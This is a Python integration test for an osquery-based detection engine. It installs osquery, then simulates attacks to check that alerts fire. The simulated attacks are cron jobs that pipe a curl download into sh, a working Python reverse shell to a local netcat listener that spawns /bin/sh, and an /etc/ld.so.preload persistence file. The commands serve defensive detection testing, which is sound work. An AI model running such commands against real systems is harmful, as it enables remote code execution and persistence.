"""RUNTIME-05: the osquery results and snapshot logs of a real osqueryd."""

import json
import os
import subprocess
import time

from harness import HOST, Engine, check, fetch, file_lines, main, note, run, sh

ROW = "RUNTIME-05"
VERSION = "5.24.1"
URL = f"https://github.com/osquery/osquery/releases/download/{VERSION}/osquery_{VERSION}-1.linux_amd64.deb"
SHA256 = "c6a37aec1156712cce0fafeb01a3697a2b73a1863a2b39fc3473b07600aea68d"
RESULTS = "/var/log/osquery/osqueryd.results.log"
SNAPSHOTS = "/var/log/osquery/osqueryd.snapshots.log"

SCHEDULE = {
    "crontab": {"query": "SELECT * FROM crontab;", "interval": 5},
    "processes": {"query": "SELECT pid, name, path, cmdline, uid FROM processes;", "interval": 5},
    "sockets": {"query": "SELECT pid, local_address, remote_address, remote_port FROM process_open_sockets "
                         "WHERE remote_port <> 0;", "interval": 5},
    "file_events": {"query": "SELECT * FROM file_events;", "interval": 5, "removed": False},
    "crontab_snapshot": {"query": "SELECT * FROM crontab;", "interval": 15, "snapshot": True},
}


def configure(extra_flags=()):
    config = {"schedule": SCHEDULE, "file_paths": {"etc": ["/etc/%"]}}
    with open("/etc/osquery/osquery.conf", "w") as f:
        json.dump(config, f, indent=1)
    flags = ["--disable_events=false", "--enable_file_events=true", "--schedule_splay_percent=0",
             "--logger_path=/var/log/osquery", *extra_flags]
    with open("/etc/osquery/osquery.flags", "w") as f:
        f.write("\n".join(flags) + "\n")


def cron(name, line):
    path = "/etc/cron.d/" + name
    with open(path, "w") as f:
        f.write(line + "\n")
    os.chmod(path, 0o644)


def persistence(marker):
    return lambda a: a["title"] == "Malicious Persistence Mechanism Detected" and marker in a["description"]


def ordinary():
    sh("ls /etc > /dev/null; git --version; df -h > /dev/null; curl -s https://127.0.0.1:9 || true; id", ok=False)


def rotate():
    with open("/etc/logrotate.d/osquery-test", "w") as f:
        f.write("/var/log/osquery/*.log {\n  su root root\n  rotate 10\n  missingok\n  create 0600 root root\n}\n")
    run("logrotate", "-f", "/etc/logrotate.d/osquery-test")


def test():
    os.makedirs("downloads", exist_ok=True)
    deb = fetch(URL, "downloads/osquery.deb", SHA256)
    run("dpkg", "-i", deb)
    version = run("osqueryd", "--version").strip()
    check(f"C04 {ROW} install", VERSION in version, f"dpkg -i of the official package: {version}")
    configure()
    sh("systemctl stop osqueryd; rm -rf /var/log/osquery/*", ok=False)

    engine = Engine([("osquery", RESULTS), ("osquery", SNAPSHOTS)]).start()
    run("systemctl", "start", "osqueryd")
    engine.wait_open(0)
    engine.wait_open(1)

    engine.quiet(f"{ROW} quiet", 75, ordinary)

    # A cron job that downloads and runs a script, never due during the test.
    cron("onesec-test-a", "59 23 31 12 * root curl -s http://127.0.0.1:9/alpha.sh | sh")
    # A real reverse shell to a listener on this computer.
    listener = subprocess.Popen(["nc", "-l", "127.0.0.1", "4444"], stdin=subprocess.PIPE,
                                stdout=subprocess.DEVNULL)
    time.sleep(1)
    shell = subprocess.Popen(["python3", "-c",
                              "import socket,os,pty;s=socket.socket();s.connect(('127.0.0.1',4444));"
                              "[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn('/bin/sh')"])
    # An empty preload file, a classic way to stay.
    sh("touch /etc/ld.so.preload")

    cron_alert = engine.expect(f"{ROW} cron alert", "new cron job seen by the crontab query", persistence("alpha.sh"))
    if cron_alert:
        a = cron_alert[0]
        meta = a.get("metadata", {})
        check(f"{ROW} cron names", meta.get("process_host") == HOST and "curl -s http://127.0.0.1:9/alpha.sh" in a["description"]
              and "/etc/cron.d/onesec-test-a" in a["description"],
              f"host={meta.get('process_host')} program and file in the text; the text names neither osquery nor the query")
    file_alert = engine.expect(f"{ROW} file alert", "file_events row for /etc/ld.so.preload",
                               lambda a: a["title"] == "Sensitive File Modified" and "/etc/ld.so.preload" in a["description"])
    shells = engine.expect(f"{ROW} process alert", "process row of a real reverse shell",
                           lambda a: a.get("metadata", {}).get("runtime_event_type") == "process_start"
                           and a["severity"] in ("HIGH", "CRITICAL") and "4444" in a["description"])
    engine.observed(f"{ROW} report", "osquery", cron_alert + file_alert + shells)
    shell.kill()
    listener.kill()

    # Rotation while the engine runs.
    rotate()
    cron("onesec-test-b", "59 23 31 12 * root curl -s http://127.0.0.1:9/bravo.sh | sh")
    engine.expect(f"{ROW} after rotation", "cron job added after logrotate", persistence("bravo.sh"))

    # Restart, now with the batch format (one line per query) and numbers as numbers.
    configure(["--log_result_events=false", "--logger_numerics=true"])
    run("systemctl", "restart", "osqueryd")
    time.sleep(8)
    cron("onesec-test-c", "59 23 31 12 * root curl -s http://127.0.0.1:9/charlie.sh | sh")
    engine.expect(f"{ROW} after restart", "cron job added after a restart, batch format", persistence("charlie.sh"))
    time.sleep(20)

    run("systemctl", "stop", "osqueryd")
    engine.settle(0)
    note("sample result line: " + sh(f"head -c 600 {RESULTS}"))
    engine.account(f"{ROW} results log", file_lines(RESULTS + "*"), 0)
    engine.account(f"{ROW} snapshot log", file_lines(SNAPSHOTS + "*"), 1)
    engine.evidence()

    sh("rm -f /etc/cron.d/onesec-test-* /etc/ld.so.preload /etc/logrotate.d/osquery-test")
    run("apt-get", "remove", "--purge", "-y", "osquery")
    gone = sh("command -v osqueryd || echo gone; systemctl is-active osqueryd || true", ok=False)
    check(f"C04 {ROW} removal", "gone" in gone and "inactive" in gone, f"after apt-get remove --purge: {gone.split()}")
    engine.healthy(f"C04 {ROW} engine after removal")


main(test)
